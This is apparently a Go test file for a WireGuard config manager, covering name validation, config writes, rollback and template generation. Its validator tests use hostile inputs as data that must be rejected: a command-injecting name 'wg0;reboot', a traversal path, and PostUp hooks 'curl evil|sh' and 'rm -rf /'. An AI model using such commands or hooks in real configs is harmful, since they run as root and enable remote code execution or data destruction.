package wg

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"golang.zx2c4.com/wireguard/wgctrl/wgtypes"
)

func TestValidateName(t *testing.T) {
	ok := []string{"wg0", "wg-test", "a", "w0123456789012", "edge_1"}
	for _, n := range ok {
		if err := validateName(n); err != nil {
			t.Errorf("validateName(%q) = %v, want nil", n, err)
		}
	}
	bad := []string{"", "WG0", "wg 0", "wg0;reboot", "toolonginterface", "../etc", "wg0\n", "wg0/x"}
	for _, n := range bad {
		if err := validateName(n); err == nil {
			t.Errorf("validateName(%q) = nil, want error", n)
		}
	}
}

var errUnitTest = os.ErrNotExist

// applyFake stands in for the wgctrl client. up controls whether Device reports
// the interface as present; confErr makes ConfigureDevice fail.
type applyFake struct {
	up         bool
	confErr    error
	configured int
}

func (f *applyFake) Devices() ([]*wgtypes.Device, error) { return nil, nil }
func (f *applyFake) Device(name string) (*wgtypes.Device, error) {
	if f.up {
		return &wgtypes.Device{Name: name}, nil
	}
	return nil, errUnitTest
}
func (f *applyFake) ConfigureDevice(string, wgtypes.Config) error {
	f.configured++
	return f.confErr
}
func (f *applyFake) Close() error { return nil }

// stubIP records the directly-exec'd `ip` calls (and returns no current
// addresses for `ip addr show`), replacing the real command runner.
func stubIP(t *testing.T) *[]string {
	t.Helper()
	var calls []string
	orig := runCmd
	runCmd = func(name string, args ...string) (string, error) {
		calls = append(calls, name+" "+strings.Join(args, " "))
		return "", nil
	}
	t.Cleanup(func() { runCmd = orig })
	return &calls
}

// key returns a fresh, valid base64 WireGuard private key for a config body.
func key(t *testing.T) string {
	t.Helper()
	k, err := wgtypes.GeneratePrivateKey()
	if err != nil {
		t.Fatal(err)
	}
	return k.String()
}

func TestWriteConfigRejectsBadName(t *testing.T) {
	confDir = t.TempDir()
	if err := (&Manager{}).WriteConfig("Bad Name", "[Interface]\n"); err == nil {
		t.Fatal("bad name accepted")
	}
	if err := (&Manager{}).WriteConfig("wg0", "   "); err == nil {
		t.Fatal("empty config accepted")
	}
}

func TestWriteConfigWritesAndBringsUp(t *testing.T) {
	confDir = t.TempDir()
	calls := stubIP(t)
	fc := &applyFake{up: false} // not up -> create + address + up
	m := &Manager{c: fc}

	text := "[Interface]\nPrivateKey = " + key(t) + "\nAddress = 10.9.0.1/24\nListenPort = 51820\n"
	if err := m.WriteConfig("wg0", text); err != nil {
		t.Fatalf("WriteConfig: %v", err)
	}

	path := filepath.Join(confDir, "wg0.conf")
	got, err := os.ReadFile(path)
	if err != nil {
		t.Fatalf("config not written: %v", err)
	}
	if string(got) != text {
		t.Fatalf("config content = %q, want %q", got, text)
	}
	if info, _ := os.Stat(path); info.Mode().Perm() != 0o600 {
		t.Errorf("config perms = %o, want 600", info.Mode().Perm())
	}
	if fc.configured == 0 {
		t.Error("ConfigureDevice not called")
	}
	if !containsPrefix(*calls, "ip link add wg0 type wireguard") {
		t.Errorf("interface not created: %v", *calls)
	}
	if !contains(*calls, "ip link set wg0 up") {
		t.Errorf("interface not brought up: %v", *calls)
	}
	if !containsPrefix(*calls, "ip addr add 10.9.0.1/24 dev wg0") {
		t.Errorf("address not set: %v", *calls)
	}
}

func TestWriteConfigSyncsWhenUp(t *testing.T) {
	confDir = t.TempDir()
	calls := stubIP(t)
	fc := &applyFake{up: true} // already up -> reconfigure in place, no link add
	m := &Manager{c: fc}

	if err := m.WriteConfig("wg0", "[Interface]\nPrivateKey = "+key(t)+"\n"); err != nil {
		t.Fatalf("WriteConfig: %v", err)
	}
	if fc.configured == 0 {
		t.Error("running interface not reconfigured")
	}
	if containsPrefix(*calls, "ip link add") {
		t.Errorf("running interface should not be re-created: %v", *calls)
	}
}

func TestWriteConfigRollsBackOnApplyFailure(t *testing.T) {
	confDir = t.TempDir()
	stubIP(t)
	path := filepath.Join(confDir, "wg0.conf")
	good := "[Interface]\nPrivateKey = " + key(t) + "\n"
	if err := os.WriteFile(path, []byte(good), 0o600); err != nil {
		t.Fatal(err)
	}
	m := &Manager{c: &applyFake{up: true, confErr: errUnitTest}} // apply fails

	if err := m.WriteConfig("wg0", "[Interface]\nPrivateKey = "+key(t)+"\n"); err == nil {
		t.Fatal("apply failure not reported")
	}
	got, _ := os.ReadFile(path)
	if string(got) != good {
		t.Errorf("file not rolled back after failed apply: got %q", got)
	}
}

func TestNewConfigRefusesExisting(t *testing.T) {
	confDir = t.TempDir()
	if err := os.WriteFile(filepath.Join(confDir, "wg0.conf"), []byte("x"), 0o600); err != nil {
		t.Fatal(err)
	}
	if _, err := (&Manager{}).NewConfig("wg0", ""); err == nil {
		t.Fatal("overwrote an existing config")
	}
}

func TestNewConfigTemplateReturnsPublicKey(t *testing.T) {
	confDir = t.TempDir()
	// The template is written but not applied; the client only answers "no such device".
	m := &Manager{c: &fakeClient{devices: map[string]*wgtypes.Device{}}}
	pub, err := m.NewConfig("wg1", "")
	if err != nil {
		t.Fatalf("NewConfig: %v", err)
	}
	if pub == "" {
		t.Fatal("template did not return a public key")
	}
	data, err := os.ReadFile(filepath.Join(confDir, "wg1.conf"))
	if err != nil {
		t.Fatalf("template not written: %v", err)
	}
	if !strings.Contains(string(data), "PrivateKey =") {
		t.Error("template missing private key")
	}
}

func TestListConfigs(t *testing.T) {
	confDir = t.TempDir()
	for _, f := range []string{"wg0.conf", "edge_1.conf", "notes.txt", "BAD.conf"} {
		if err := os.WriteFile(filepath.Join(confDir, f), []byte("x"), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	names, err := (&Manager{}).ListConfigs()
	if err != nil {
		t.Fatalf("ListConfigs: %v", err)
	}
	// Only valid interface names, .conf only, sorted; BAD.conf and notes.txt out.
	want := []string{"edge_1", "wg0"}
	if strings.Join(names, ",") != strings.Join(want, ",") {
		t.Errorf("ListConfigs = %v, want %v", names, want)
	}
}

func contains(xs []string, want string) bool {
	for _, x := range xs {
		if x == want {
			return true
		}
	}
	return false
}

func containsPrefix(xs []string, prefix string) bool {
	for _, x := range xs {
		if strings.HasPrefix(x, prefix) {
			return true
		}
	}
	return false
}

func TestRejectShellHooks(t *testing.T) {
	// PostUp/PostDown/PreUp/PreDown/SaveConfig run as root — must be refused, in
	// any case and with leading whitespace.
	bad := []string{
		"[Interface]\nPrivateKey = x\nPostUp = curl evil|sh\n",
		"[Interface]\n  postup = /bin/rm -rf /\n",
		"[Interface]\nPostDown=x\n",
		"[Interface]\nSaveConfig = true\n",
	}
	for _, c := range bad {
		if err := rejectShellHooks(c); err == nil {
			t.Errorf("shell hook not rejected:\n%s", c)
		}
	}
	// A plain interface + peer must pass.
	ok := "[Interface]\nPrivateKey = x\nAddress = 10.9.0.1/24\n[Peer]\nPublicKey = y\nAllowedIPs = 10.9.0.2/32\n"
	if err := rejectShellHooks(ok); err != nil {
		t.Errorf("clean config wrongly rejected: %v", err)
	}
}

func TestTemplateTextParses(t *testing.T) {
	if got, err := ListenPort(TemplateText); err != nil || got == 0 {
		t.Fatalf("TemplateText port %d (%v)", got, err)
	}
}

func TestNewConfigRefusesForeignLiveInterface(t *testing.T) {
	confDir = t.TempDir()
	m := &Manager{c: &fakeClient{devices: map[string]*wgtypes.Device{"wg0": {Name: "wg0"}}}}
	if _, err := m.NewConfig("wg0", ""); err == nil {
		t.Fatal("took over a live interface that has no config file here")
	}
}
